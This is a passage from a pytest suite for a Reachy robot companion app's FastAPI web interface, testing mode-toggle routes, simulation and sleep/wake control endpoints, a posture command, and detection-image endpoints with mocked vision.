    assert _batch_summary_llm_isolation.exists()
    assert _batch_summary_llm_isolation.read_text() == "0"

    # GET reflects the same state
    r2 = client.get("/notify/batch_summary_llm")
    assert r2.json() == {"active": False, "source": "file"}


def test_batch_summary_llm_delete_reverts_to_default(client, _batch_summary_llm_isolation):
    """POST off → DELETE → file gone, GET back to active=True."""
    client.post("/notify/batch_summary_llm", json={"active": False})
    assert _batch_summary_llm_isolation.exists()

    r = client.delete("/notify/batch_summary_llm")
    assert r.status_code == 200
    body = r.json()
    assert body["ok"] is True
    assert body["cleared"] is True
    assert body["active"] is True
    assert body["source"] == "default"
    assert not _batch_summary_llm_isolation.exists()

    # Second DELETE is idempotent (cleared=False)
    r2 = client.delete("/notify/batch_summary_llm")
    assert r2.json()["cleared"] is False


# ---- M20.12 — per-notification LLM brief-mode toggle routes --------------


@pytest.fixture
def _interpret_mode_isolation(tmp_path, monkeypatch):
    """Redirect the M20.12 interpret-mode toggle file to a tmp path.
    Without this, the real /tmp/reachy-interpret-mode leaks state between
    test runs."""
    from reachy_subconscious_expression_app import notifications as notif_mod
    p = tmp_path / "reachy-interpret-mode"
    monkeypatch.setattr(notif_mod, "INTERPRET_MODE_FILE", p)
    return p


def test_interpret_mode_get_defaults_to_on(client, _interpret_mode_isolation):
    """GET with no file present returns active=True, source='default'."""
    r = client.get("/notify/interpret_mode")
    assert r.status_code == 200
    body = r.json()
    assert body["active"] is True
    assert body["source"] == "default"


def test_interpret_mode_post_disable_then_get(client, _interpret_mode_isolation):
    """POST {active: false} flips to off + source=file; GET sees it."""
    r = client.post("/notify/interpret_mode", json={"active": False})
    assert r.status_code == 200
    body = r.json()
    assert body["ok"] is True
    assert body["active"] is False
    assert body["source"] == "file"
    assert _interpret_mode_isolation.exists()
    assert _interpret_mode_isolation.read_text() == "0"

    # GET reflects the same state
    r2 = client.get("/notify/interpret_mode")
    assert r2.json() == {"active": False, "source": "file"}


def test_interpret_mode_delete_reverts_to_default(client, _interpret_mode_isolation):
    """POST off → DELETE → file gone, GET back to active=True."""
    client.post("/notify/interpret_mode", json={"active": False})
    assert _interpret_mode_isolation.exists()

    r = client.delete("/notify/interpret_mode")
    assert r.status_code == 200
    body = r.json()
    assert body["ok"] is True
    assert body["cleared"] is True
    assert body["active"] is True
    assert body["source"] == "default"
    assert not _interpret_mode_isolation.exists()


# ---- M20.10 — intro-attention-pool toggle routes -------------------------


@pytest.fixture
def _intro_pool_mode_isolation(tmp_path, monkeypatch):
    """Redirect INTRO_POOL_MODE_FILE to a tmp path so the real /tmp file
    (if any) doesn't leak state between test runs."""
    from reachy_subconscious_expression_app import notifications as notif_mod
    p = tmp_path / "reachy-intro-pool-mode"
    monkeypatch.setattr(notif_mod, "INTRO_POOL_MODE_FILE", p)
    return p


def test_intro_pool_mode_get_defaults(client, _intro_pool_mode_isolation):
    """GET with no file → mode='by_source', source='default'."""
    r = client.get("/notify/intro_pool_mode")
    assert r.status_code == 200
    body = r.json()
    assert body["mode"] == "by_source"
    assert body["default"] == "by_source"
    assert body["source"] == "default"
    assert set(body["modes"]) == {"fixed", "by_source", "random_pool"}


def test_intro_pool_mode_post_sets_mode(client, _intro_pool_mode_isolation):
    """POST {mode: 'fixed'} flips state; GET reflects it."""
    r = client.post("/notify/intro_pool_mode", json={"mode": "fixed"})
    assert r.status_code == 200
    body = r.json()
    assert body["ok"] is True
    assert body["mode"] == "fixed"
    assert body["source"] == "file"
    assert _intro_pool_mode_isolation.read_text() == "fixed"

    r2 = client.get("/notify/intro_pool_mode")
    assert r2.json()["mode"] == "fixed"


def test_intro_pool_mode_post_rejects_unknown_mode(
    client, _intro_pool_mode_isolation,
):
    """POST with an unrecognised mode → 422 (schema-layer rejection,
    M49.1 — was 400 from a runtime check; the schema's enum now surfaces
    the valid options to clients via /openapi.json), file NOT written."""
    r = client.post("/notify/intro_pool_mode", json={"mode": "garbage"})
    assert r.status_code == 422
    # FastAPI's default 422 envelope: {detail: [...]}
    body = r.json()
    assert "detail" in body
    assert not _intro_pool_mode_isolation.exists()


def test_intro_pool_mode_delete_reverts_to_default(
    client, _intro_pool_mode_isolation,
):
    """POST off then DELETE → file gone, GET back to default."""
    client.post("/notify/intro_pool_mode", json={"mode": "random_pool"})
    assert _intro_pool_mode_isolation.exists()

    r = client.delete("/notify/intro_pool_mode")
    body = r.json()
    assert body["ok"] is True
    assert body["cleared"] is True
    assert body["mode"] == "by_source"
    assert not _intro_pool_mode_isolation.exists()

    r2 = client.delete("/notify/intro_pool_mode")
    assert r2.json()["cleared"] is False   # idempotent


# ---- M71: WebUI simulation controls --------------------------------------


@pytest.fixture
def _sim_request_isolation(tmp_path, monkeypatch):
    """Redirect the shared guardian-request channel into tmp so /simulate/wake
    doesn't write the real /tmp control file."""
    p = tmp_path / "guardian-request.txt"
    monkeypatch.setenv("REACHY_GUARDIAN_REQUEST_FILE", str(p))
    return p


@pytest.fixture
def _sim_inject_isolation(tmp_path, monkeypatch):
    """Redirect the conv-inject inbox into tmp so /simulate/text doesn't write
    the real persistent file."""
    from reachy_subconscious_expression_app.agents import completion_handler as ch
    p = tmp_path / "conv-inject.jsonl"
    monkeypatch.setattr(ch, "CONV_INJECT_FILE", p)
    return p


def test_motors_renders_simulation_panel(client):
    """The Motors tab carries the M71 simulation buttons + model picker
    (moved off Signals so Signals stays read-only telemetry)."""
    r = client.get("/motors")
    assert r.status_code == 200
    assert 'data-testid="simulate-wake-btn"' in r.text
    assert 'data-testid="simulate-text-btn"' in r.text
    assert 'data-testid="sim-text-input"' in r.text
    # ...and Signals no longer embeds them
    r = client.get("/signals")
    assert 'data-testid="simulate-wake-btn"' not in r.text


def test_simulate_wake_writes_verb_with_model(client, _sim_request_isolation):
    """POST /simulate/wake writes simulate_wake:<model> to the control channel."""
    from reachy_subconscious_expression_app.core import live_contracts as lc
    r = client.post("/simulate/wake", data={"model": "okay_nabu"})
    assert r.status_code == 200
    body = r.json()
    assert body["ok"] is True
    assert body["verb"] == "simulate_wake"
    assert body["model"] == "okay_nabu"
    # the guardian poll-loop will read this exact file
    verb, arg = lc.consume_guardian_request_full(_sim_request_isolation)
    assert verb == "simulate_wake"
    assert arg == "okay_nabu"


def test_simulate_wake_empty_model_writes_argless(client, _sim_request_isolation):
    """An empty model → bare verb, guardian falls back to its default."""
    from reachy_subconscious_expression_app.core import live_contracts as lc
    r = client.post("/simulate/wake", data={"model": ""})
    assert r.status_code == 200
    assert r.json()["model"] is None
    verb, arg = lc.consume_guardian_request_full(_sim_request_isolation)
    assert verb == "simulate_wake"
    assert arg is None


def test_simulate_text_injects_user_turn(client, _sim_inject_isolation):
    """POST /simulate/text defaults role=user and writes one JSONL line."""
    import json
    r = client.post("/simulate/text", data={"text": "what time is it?"})
    assert r.status_code == 200
    body = r.json()
    assert body["ok"] is True
    assert body["role"] == "user"
    lines = _sim_inject_isolation.read_text().splitlines()
    assert len(lines) == 1
    obj = json.loads(lines[0])
    assert obj["role"] == "user"
    assert obj["content"] == "what time is it?"


def test_simulate_text_system_role(client, _sim_inject_isolation):
    """role=system is honoured (passive note path preserved)."""
    import json
    r = client.post("/simulate/text",
                    data={"text": "ambient note", "role": "system"})
    assert r.status_code == 200
    assert r.json()["role"] == "system"
    obj = json.loads(_sim_inject_isolation.read_text().splitlines()[0])
    assert obj["role"] == "system"


def test_simulate_text_rejects_empty(client, _sim_inject_isolation):
    """Empty/whitespace text → 400, nothing written."""
    r = client.post("/simulate/text", data={"text": "   "})
    assert r.status_code == 400
    assert not _sim_inject_isolation.exists()


# ---- M8 legacy sleep/wake routes — now via the shared control channel ------
#
# /sleep and /wake predate M59. They used to hand-write a 3-line
# ``verb\nreason\nts`` payload to a HARD-CODED /tmp path, ignoring
# REACHY_GUARDIAN_REQUEST_FILE and bypassing the atomic-write helper. They now
# go through live_contracts.write_guardian_request like every other control
# verb: one env-overridable, atomic, single verb line. Reusing
# _sim_request_isolation (which redirects the env var) proves the override is
# honoured — a write to the redirected tmp file, never the real /tmp control
# file.


def test_sleep_writes_bare_verb_via_overridable_channel(client, _sim_request_isolation):
    """POST /sleep writes the bare ``sleep`` verb to the env-redirected channel
    (honouring REACHY_GUARDIAN_REQUEST_FILE — no longer the hard-coded /tmp file)
    and echoes the operator's reason back unchanged."""
    from reachy_subconscious_expression_app.core import live_contracts as lc
    r = client.post("/sleep", data={"reason": "nap-time"})
    assert r.status_code == 200
    assert r.json() == {"ok": True, "action": "sleep", "reason": "nap-time"}
    # single-line verb payload landed in the redirected file (not /tmp)...
    assert _sim_request_isolation.read_text() == "sleep\n"
    # ...and the guardian's consumer parses it as the bare verb, no arg.
    verb, arg = lc.consume_guardian_request_full(_sim_request_isolation)
    assert verb == lc.VERB_SLEEP
    assert arg is None


def test_wake_writes_bare_verb_via_overridable_channel(client, _sim_request_isolation):
    """POST /wake mirrors /sleep — the bare ``wake`` verb through the same
    env-overridable, single-line contract, echoing the operator's reason."""
    from reachy_subconscious_expression_app.core import live_contracts as lc
    r = client.post("/wake", data={"reason": "back-online"})
    assert r.status_code == 200
    assert r.json() == {"ok": True, "action": "wake", "reason": "back-online"}
    assert _sim_request_isolation.read_text() == "wake\n"
    verb, arg = lc.consume_guardian_request_full(_sim_request_isolation)
    assert verb == lc.VERB_WAKE
    assert arg is None


# ---- /control/stand_up_straight — manual neutral-posture control ------------


@pytest.fixture
def _isolated_desires_queue(tmp_path, monkeypatch):
    """Redirect the desires queue the control routes construct (`DesiresQueue()`)
    to a tmp file so the test never touches the real /tmp/reachy-desires.jsonl."""
    from reachy_subconscious_expression_app.core import queue as queue_mod
    p = tmp_path / "desires.jsonl"
    real = queue_mod.DesiresQueue
    monkeypatch.setattr(queue_mod, "DesiresQueue", lambda: real(path=p))
    return p


def test_control_stand_up_straight_queues_desire(client, _isolated_desires_queue):
    """POST /control/stand_up_straight → 200 + {ok, action} and a
    ``stand_up_straight``-marker desire lands on the desires queue (the WebUI
    is a sidecar — it signals the subconscious motor owner, never drives
    motors itself)."""
    import json
    r = client.post("/control/stand_up_straight")
    assert r.status_code == 200
    assert r.json() == {"ok": True, "action": "stand_up_straight"}
    # Exactly one desire landed on the (redirected) queue...
    lines = _isolated_desires_queue.read_text().splitlines()
    assert len(lines) == 1
    obj = json.loads(lines[0])
    # ...carrying the marker primitive the motion executor special-cases.
    assert obj["primitives"] == ["stand_up_straight"]
    assert obj["source"] == "reaction"
    assert obj["intent"] == "calm"


def test_glance_tab_renders_mode_and_journal(client):
    """The dumbed-down Glance tab renders its two pieces: the current-mode
    card and the recent-activity journal (data comes client-side from the
    existing /state, /guard/status, /diary/data endpoints)."""
    r = client.get("/glance")
    assert r.status_code == 200
    t = r.text
    assert 'data-testid="glance-mode"' in t
    assert 'data-testid="glance-journal"' in t


def test_glance_appears_in_nav(client):
    """Glance is wired into the Live nav group on every page."""
    assert 'href="/glance"' in client.get("/overview").text


def test_glance_has_four_mode_switcher_buttons(client):
    """The redesigned Glance is a 4-mode switcher: idle / active / guard / personas
    (formerly labeled 'custom' internally). The button must read 'Personas'."""
    t = client.get("/glance").text
    for tid in ("mode-idle", "mode-active", "mode-guard", "mode-personas"):
        assert f'data-testid="{tid}"' in t
    assert 'Personas' in t  # visible button label, not 'Custom'
    assert 'href="/overview"' in t


def test_active_detection_meta_and_image_endpoints(client, tmp_path, monkeypatch):
    """New endpoints for active image+vector component return data when persisted, 404/empty otherwise."""
    import os
    for fn in ("/tmp/active_last_detection.json", "/tmp/active_last_detection.jpg"):
        try: os.unlink(fn)
        except: pass
    # no data
    r = client.get("/active/last_detection")
    assert r.status_code == 200
    j = r.json()
    assert j.get("present") is False

    # persist fake via SHIPPED _persist_active_detection (drives real path, not direct write)
    import time
    from pathlib import Path
    from reachy_subconscious_expression_app.guardian.orchestrator import Guardian
    jpeg = b"\xff\xd8\xff" + b"fakejpeg" + b"\xff\xd9"
    g = object.__new__(Guardian)
    g._persist_active_detection(jpeg, 0.13, 1.97, True, True)

    rj = client.get("/active/last_detection")
    assert rj.status_code == 200
    jj = rj.json()
    assert jj["present"] is True
    assert abs(jj["yaw_delta"] - 0.13) < 0.001
    assert abs(jj["pitch_delta"] - 1.97) < 0.01
    assert jj["has_person"] and jj["has_face"]
    assert "/active/last_detection.jpg" in jj.get("image_url", "")

    ri = client.get("/active/last_detection.jpg")
    assert ri.status_code == 200
    assert ri.headers["content-type"].startswith("image/")
    assert len(ri.content) > 5

    # drive with REAL res from _active_grab_and_detect_person() (supports Tiered post-merge) then _persist_from_res + route
    from unittest.mock import MagicMock, patch
    from reachy_subconscious_expression_app.guardian.orchestrator import Guardian
    from reachy_subconscious_expression_app.guard.vision import TieredDetector, Detection
    g2 = object.__new__(Guardian)
    fake_frame = MagicMock()
    fake_frame.shape = (480, 640, 3)
    g2._reachy = MagicMock()
    g2._reachy.media.get_frame.return_value = fake_frame

    def _y(f): return [Detection("person", 0.9, (100, 190, 90, 120), "yolo")]
    fake_clf = MagicMock(); fake_clf.empty.return_value = False
    with patch("cv2.CascadeClassifier", return_value=fake_clf, create=True), patch("cv2.data.haarcascades", "/", create=True):
        tdet = TieredDetector(yolo_loader=lambda: _y)
        tdet._haar_pass = lambda fr: [Detection("face", 0.7, (105, 195, 50, 55), "haar")]
    g2._wake_person_detector = tdet
    with patch('reachy_subconscious_expression_app.guardian.orchestrator._get_guard_detector', return_value=tdet):
        real_res = g2._active_grab_and_detect_person()
    assert real_res.get("has_face"), "real grab via Tiered+merge must provide has_face for pitch vector"
    assert real_res.get("present")
    j2 = real_res.get("jpeg") or jpeg
    g2._persist_from_res(real_res, j2)
    rj2 = client.get("/active/last_detection")
    jj2 = rj2.json()
    assert jj2["has_person"] and jj2["has_face"]
    # pitch delta present for labelled vector
    assert "pitch_delta" in jj2
    # image_url when jpeg was provided to persist
    if j2:
        assert "image_url" in jj2 or jj2.get("image_url")

    # also: when no jpeg (encode fail case), metadata still serves present+has_face so vectors show (x-show on present now)
    for fn in ("/tmp/active_last_detection.json", "/tmp/active_last_detection.jpg"):
        try: os.unlink(fn)
        except: pass
    g3 = object.__new__(Guardian)
    g3._persist_from_res({"present": True, "center_offset": 0.05, "vertical_offset": -0.1, "has_person": True, "has_face": True}, None)
    rj3 = client.get("/active/last_detection")
    jj3 = rj3.json()
    assert jj3.get("present") is True
    assert jj3["has_face"]
    assert "pitch_delta" in jj3
    # no image_url, but data for vectors is there
    assert "image_url" not in jj3 or not jj3.get("image_url")


def test_glance_active_panel_has_image_vector_component(client):
    """Template contains the conditional image+two-vectors component for yaw/pitch."""
    t = client.get("/glance").text
    assert 'x-show="detection && detection.present"' in t
    # img is separately gated (no 404 when no image_url); vectors use has_*
    assert 'x-show="detection.image_url"' in t or "image_url" in t
    assert 'active/last_detection' in t  # image url or endpoint
    assert 'yaw' in t and 'pitch' in t
    # two separate vector svgs
    assert t.count('<svg') >= 2
    assert 'yaw_delta' in t or 'yaw' in t.lower()
    assert 'pitch_delta' in t or 'pitch' in t.lower()
    assert 'rad' in t or '°' in t  # units labelled
